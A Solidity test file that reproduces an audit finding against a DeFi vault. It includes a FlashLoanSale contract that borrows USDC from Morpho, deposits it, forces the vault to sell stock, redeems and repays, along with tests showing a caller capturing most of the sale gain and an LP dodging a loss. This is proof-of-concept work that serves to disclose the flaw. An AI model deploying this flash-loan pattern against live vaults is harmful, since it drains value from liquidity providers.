// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {IMorpho} from "@morpho-blue/interfaces/IMorpho.sol";
import {IMorphoFlashLoanCallback} from "@morpho-blue/interfaces/IMorphoCallbacks.sol";
import {IPoolManager} from "@uniswap/v4-core/src/interfaces/IPoolManager.sol";
import {PoolKey} from "@uniswap/v4-core/src/types/PoolKey.sol";
import {TickMath} from "@uniswap/v4-core/src/libraries/TickMath.sol";
import {PoolSwapTest} from "@uniswap/v4-core/src/test/PoolSwapTest.sol";

import {Units} from "../../src/libs/Units.sol";
import {Seiz3VaultRemote} from "../../src/remote/Seiz3VaultRemote.sol";
import {RemoteBase} from "./RemoteBase.sol";

/// @notice The attack as one call: flash-borrow USDC from Morpho (no fee), deposit it into the vault, make the vault sell
///         stock over the oracle price, redeem, repay. It needs no role, and no money unless it buys the stock itself.
contract FlashLoanSale is IMorphoFlashLoanCallback {
    IMorpho internal immutable morpho;
    Seiz3VaultRemote internal immutable vault;
    IERC20 internal immutable usdc;
    PoolSwapTest internal immutable router;
    PoolKey internal key;

    constructor(IMorpho morpho_, Seiz3VaultRemote vault_, PoolSwapTest router_, PoolKey memory key_) {
        morpho = morpho_;
        vault = vault_;
        usdc = vault_.usdc();
        router = router_;
        key = key_;
    }

    /// @param nvdaxOut stock to buy through the hook, or 0 to have the vault sell a chunk into the pool (`unwindStep`)
    function run(uint256 nvdaxOut, uint256 loan) external {
        morpho.flashLoan(address(usdc), loan, abi.encode(nvdaxOut));
    }

    function onMorphoFlashLoan(uint256 loan, bytes calldata data) external {
        uint256 nvdaxOut = abi.decode(data, (uint256));
        usdc.approve(address(vault), loan);
        uint256 shares = vault.deposit(loan, address(this));
        if (nvdaxOut == 0) vault.unwindStep();
        else _buy(nvdaxOut);
        vault.redeem(shares, address(this), address(this));
        usdc.approve(address(morpho), loan);
    }

    function _buy(uint256 nvdaxOut) internal {
        bool zeroForOne = !vault.nvdaxIsCurrency0();
        usdc.approve(address(router), type(uint256).max);
        router.swap(
            key,
            IPoolManager.SwapParams({
                zeroForOne: zeroForOne,
                amountSpecified: int256(nvdaxOut),
                sqrtPriceLimitX96: zeroForOne ? TickMath.MIN_SQRT_PRICE + 1 : TickMath.MAX_SQRT_PRICE - 1
            }),
            PoolSwapTest.TestSettings({takeClaims: false, settleUsingBurn: false}),
            ""
        );
    }
}

/// @notice Audit finding 3 again (.solidity-auditor/runs/20261223-030250/full-report.md), on the way out: what the vault
///         earns or loses against the oracle when it sells stock reaches the share price at once, and anyone can make it
///         sell, by buying through the hook or by calling `unwindStep`.
contract SaleGainCaptureTest is RemoteBase {
    uint256 internal constant CHUNK = 2e18; // the most one sale can move (maxUnhedged)
    uint256 internal constant PURSE = 500e6; // pays for the stock an attacker buys

    address internal whale = makeAddr("whale");
    FlashLoanSale internal attacker;

    function setUp() public override {
        super.setUp();
        _takeAndHedge(); // 40 NVDAx to sell, after hours
        attacker = new FlashLoanSale(morpho, vault, swapRouter, key);
        usdc.mint(address(attacker), PURSE);
    }

    /// The hook's after-hours premium is there to pay for buying the short back. A buyer with a flash loan gets it back.
    function test_buyer_getsMostOfThePremiumBack() public {
        (, uint256 ask,,) = hook.quote();
        uint256 premium = Units.value(CHUNK, ask) - Units.value(CHUNK, CRASH_PX);
        assertEq(premium, 3.9086e6, "1% of 390.86 USDC");
        uint256 lpBefore = _worth(lp);

        attacker.run(CHUNK, usdc.balanceOf(address(morpho)));

        uint256 paid = PURSE - usdc.balanceOf(address(attacker));
        assertEq(nvdax.balanceOf(address(attacker)), CHUNK);
        assertLt(paid - Units.value(CHUNK, CRASH_PX), premium * 11 / 100, "89% of the premium came back");
        assertLt(_worth(lp) - lpBefore, premium * 11 / 100, "the LP who holds the stock keeps the rest");
    }

    /// The same without buying anything: the vault's own sale into the pool earns 0.74% after hours, and whoever calls it
    /// takes that.
    function test_anyone_takesTheGainOfAnUnwind() public {
        (, uint256 ask,,) = hook.quote();
        _alignPool(ask * 10_005 / 10_000); // just over the hook's ask, where the bots keep the pool
        uint256 idle = usdc.balanceOf(address(vault));
        uint256 lpBefore = _worth(lp);

        attacker.run(0, usdc.balanceOf(address(morpho)));

        uint256 taken = usdc.balanceOf(address(attacker)) - PURSE; // it has repaid the loan
        uint256 gain = usdc.balanceOf(address(vault)) + taken - idle - Units.value(CHUNK, CRASH_PX);
        assertGt(gain, 2.9e6, "the vault sold 390.86 USDC of stock for 393.76");
        assertGt(taken, gain * 89 / 100, "89% of the gain goes to a caller who put in nothing");
        assertLt(_worth(lp) - lpBefore, gain * 11 / 100);
    }

    /// The mirror image, with the pool under the oracle: an LP leaves, makes the vault sell at a loss, and comes back in
    /// the same transaction. The LPs who stayed pay its half, while 539 USDC of locked discount is there to pay for it.
    function test_lp_stepsAroundTheLossOfAnUnwind() public {
        _alignPool(CRASH_PX * 9960 / 10_000);
        uint256 shares = _deposit(whale, vault.totalAssets()); // half of the vault
        uint256 idle = usdc.balanceOf(address(vault));
        uint256 lpBefore = _worth(lp);
        uint256 whaleBefore = _worth(whale);

        vm.startPrank(whale);
        uint256 out = vault.redeem(shares, whale, whale);
        vault.unwindStep();
        usdc.approve(address(vault), out);
        vault.deposit(out, whale);
        vm.stopPrank();

        uint256 loss = Units.value(CHUNK, CRASH_PX) - (usdc.balanceOf(address(vault)) - idle);
        assertGt(loss, 2.7e6, "0.4% under the oracle, and the 0.3% pool fee");
        assertApproxEqAbs(_worth(whale), whaleBefore, 1, "the LP who stepped out lost nothing");
        assertApproxEqAbs(lpBefore - _worth(lp), loss, 1, "and the LP who stayed lost all of it, not half");
        assertGt(vault.lockedDiscount(), 539e6);
    }
}
